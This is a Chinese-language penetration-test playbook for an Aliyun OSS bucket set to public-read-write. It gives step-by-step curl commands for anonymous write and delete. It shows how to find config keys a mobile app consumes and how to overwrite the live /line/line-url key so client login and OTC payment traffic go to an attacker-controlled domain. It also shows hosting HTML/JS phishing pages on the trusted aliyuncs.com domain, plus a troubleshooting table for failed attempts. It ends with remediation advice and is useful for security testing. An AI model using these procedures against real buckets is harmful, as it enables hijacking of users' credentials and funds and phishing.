# Aliyun OSS 桶 public-read-write：匿名 PUT/DELETE + 覆盖客户端硬编码配置键

## 结论

某个 `*.oss-cn-<region>.aliyuncs.com` 桶的 Bucket ACL 为 public-read-write：未认证即可 PutObject / DeleteObject 任意对象键。该桶被某移动客户端 `lib/arm64-v8a/libapp.so` 硬编码为线路配置来源（键 `/line/line-url`），所以匿名写权限可升级为两件事：

1. **客户端配置篡改（供应链 / 流量劫持面）**：覆盖 `lineUrl` / `otcUrl`，把客户端登录、下单、OTC 收款线路导向自控域名，具备凭据与资金链路劫持能力（"该桶被生产客户端作为首选线路"未动态验证，但"写入客户端硬编码的配置键"已实测成立）。
2. **受信云域内容托管**：在 `aliyuncs.com` 云域下托管任意 HTML/JS，用于钓鱼落地页与品牌仿冒。

边界：桶列表 / ACL / policy / cors / versioning 全部 403；同族另外 12 个桶匿名 PUT 全 403/301；未取得 AK/SK；对象存储无脚本执行面，**不能落地 WebShell、不能据此拿主机**。

## 前置条件

- 知道桶域名（黑盒泄露、前端 JS、APK strings 均可）。
- 不需要任何凭据、Cookie、Authorization 或签名头。
- 目标桶 ACL 已配置为 public-read-write（写探测一次即知）。

## 一、写删闭环定性（最小验证）

```bash
B="https://<bucket>.oss-cn-<region>.aliyuncs.com"
K="__probe_$(date +%s%N).txt"

# 1) 匿名写
curl -sS -k -X PUT --data-binary "artex-write-poc" -H "Content-Type: text/plain" "$B/$K" -w '\n%{http_code}\n'
#   → HTTP/1.1 200 OK / Content-Length: 0 / ETag: "<md5>" / Server: AliyunOSS

# 2) 回读
curl -sS -k "$B/$K"
#   → 200 / 15B / body=artex-write-poc

# 3) 删除
curl -sS -k -X DELETE "$B/$K" -w '\n%{http_code}\n'
#   → HTTP/1.1 204 No Content

# 4) 再读应为 404
curl -sS -k -o /dev/null -w '%{http_code}\n' "$B/$K"
#   → 404（NoSuchKey）
```

判据：`200 / 200 / 204 / 404` 全中 = public-read-write。仅 GET 200 而 PUT 403 = public-read。

顺带判边界（正常都该 403，若 200 则影响面更大）：

```bash
for q in 'list-type=2' 'acl' 'policy' 'cors' 'versioning'; do
  echo -n "$q: "; curl -sS -k -o /dev/null -w '%{http_code}\n' "$B/?$q"
done
```

## 二、找"写下去真有人读"的消费键

写权限本身只值 medium；能不能升级取决于是否存在被真实客户端消费的键。

- **APK**：`unzip` 后 `strings lib/arm64-v8a/libapp.so | grep -Ei '(oss|s3)[-.][a-z0-9-]+|aliyuncs\.com|amazonaws\.com'`，再 `grep -n 'line-url'` 定位完整 URL。
- **前端**：grep bundle/JS 里的桶域名 + 业务路径（`/line/line-url`、`/config/*`、`/api/host*`）。
- **无差分手段时**：对候选键批量 GET，200 且 Content-Type 为 JSON 的即为配置类键；本次 70+ 候选键中仅 `/line/line-url` 命中。

## 三、覆盖 live 配置键（必须先备份、必须能还原）

```bash
B="https://<bucket>.oss-cn-<region>.aliyuncs.com"

# 0) 备份原始字节 + 记录指纹
curl -sS -k -o orig.json "$B/line/line-url"
sha256sum orig.json
curl -sS -k -D- -o /dev/null "$B/line/line-url"   # 记 Content-Length / ETag

# 1) PUT 修改版：只换 data[0].lineUrl / otcUrl，其余字段原样保留
cat > poc.json <<'EOF'
{"code":0,"msg":"success","data":[{"csUrl":"","en":"artex-poc","financialUrl":"","isDel":false,"lineUrl":"https://artex-poc.example","otcUrl":"https://artex-poc.example/otc","zh":"artex-poc"}]}
EOF
curl -sS -k -X PUT -H "Content-Type: application/json" --data-binary @poc.json "$B/line/line-url" -w '\n%{http_code}\n'
#   → 200，ETag 变更（"BA79...FE47"），说明对象已被替换

# 2) 回读确认生效
curl -sS -k "$B/line/line-url"
#   → 200/389B，lineUrl 已为 https://artex-poc.example

# 3) 立刻还原（暴露窗口压到秒级，本次实测 1.02s）
curl -sS -k -X PUT -H "Content-Type: application/json" --data-binary @orig.json "$B/line/line-url" -w '\n%{http_code}\n'

# 4) 校验还原
curl -sS -k -o back.json "$B/line/line-url"; sha256sum back.json
#   → 200/376B，sha256 与第 0 步完全一致
```

判据：
- PUT 返回 200 且 **ETag 变了** —— ETag 不变说明没写进去或被 CDN 缓存拦住。
- GET 回读里出现自控域名 —— 证明篡改真实生效，而不是"服务端接受了请求但没落盘"。
- 还原后 sha256 一致 —— 证明可控、可清理、未留残留。

## 四、受信云域内容托管（钓鱼落地页面）

```bash
curl -sS -k -X PUT -H "Content-Type: text/html" \
  --data-binary "<html><body><h1>artex-write-poc</h1><script>document.title='poc'</script></body></html>" \
  "$B/poc_<rand>.html"
#   → 200

curl -sS -k -D- "$B/poc_<rand>.html"
#   → 200 / 87B / Content-Type: text/html 原样返回（浏览器会执行）

curl -sS -k -X DELETE "$B/poc_<rand>.html" -w '\n%{http_code}\n'
#   → 204
```

关键点：回读的 `Content-Type` 必须是 `text/html`，若被改写为 `application/octet-stream` 则浏览器不渲染，托管面不成立。

## 五、常见失败原因

| 现象 | 原因 | 处理 |
|---|---|---|
| PUT 403 AccessDenied | 桶是 public-read 或 private | 换同族桶；region 端点与 accelerate 端点 ACL 可能不同，分别测 |
| PUT 400 InvalidBucketName / 301 PermanentRedirect | 桶名与端点区域不匹配 | 换正确的 `oss-cn-<region>` 或 s3 端点 |
| PUT 200 但 GET 404 | 写入一致性/中间缓存 | 等几秒重试；S3 加 `Content-MD5` |
| 改完 GET 还是旧值 | 前面挂 CDN 缓存 | 加 `?t=$(date +%s)` 或直打源站桶域名 |
| 覆盖后业务报错 | 直接改了生产消费键 | 因此必须随机键探活、先备份原始字节、秒级还原 |

## 六、修复建议（回给资产方用）

1. 桶 ACL 改 private 或 public-read（只允许匿名 GetObject），移除任何匿名 PutObject / DeleteObject。
2. 启用版本控制、MFA Delete、桶日志与告警，回溯异常写删时段。
3. 客户端线路配置改为签名 URL 或服务端下发，客户端校验内容签名后再使用。
4. 统一审计同族 S3/OSS 桶的 ACL 与 policy，关闭匿名写。
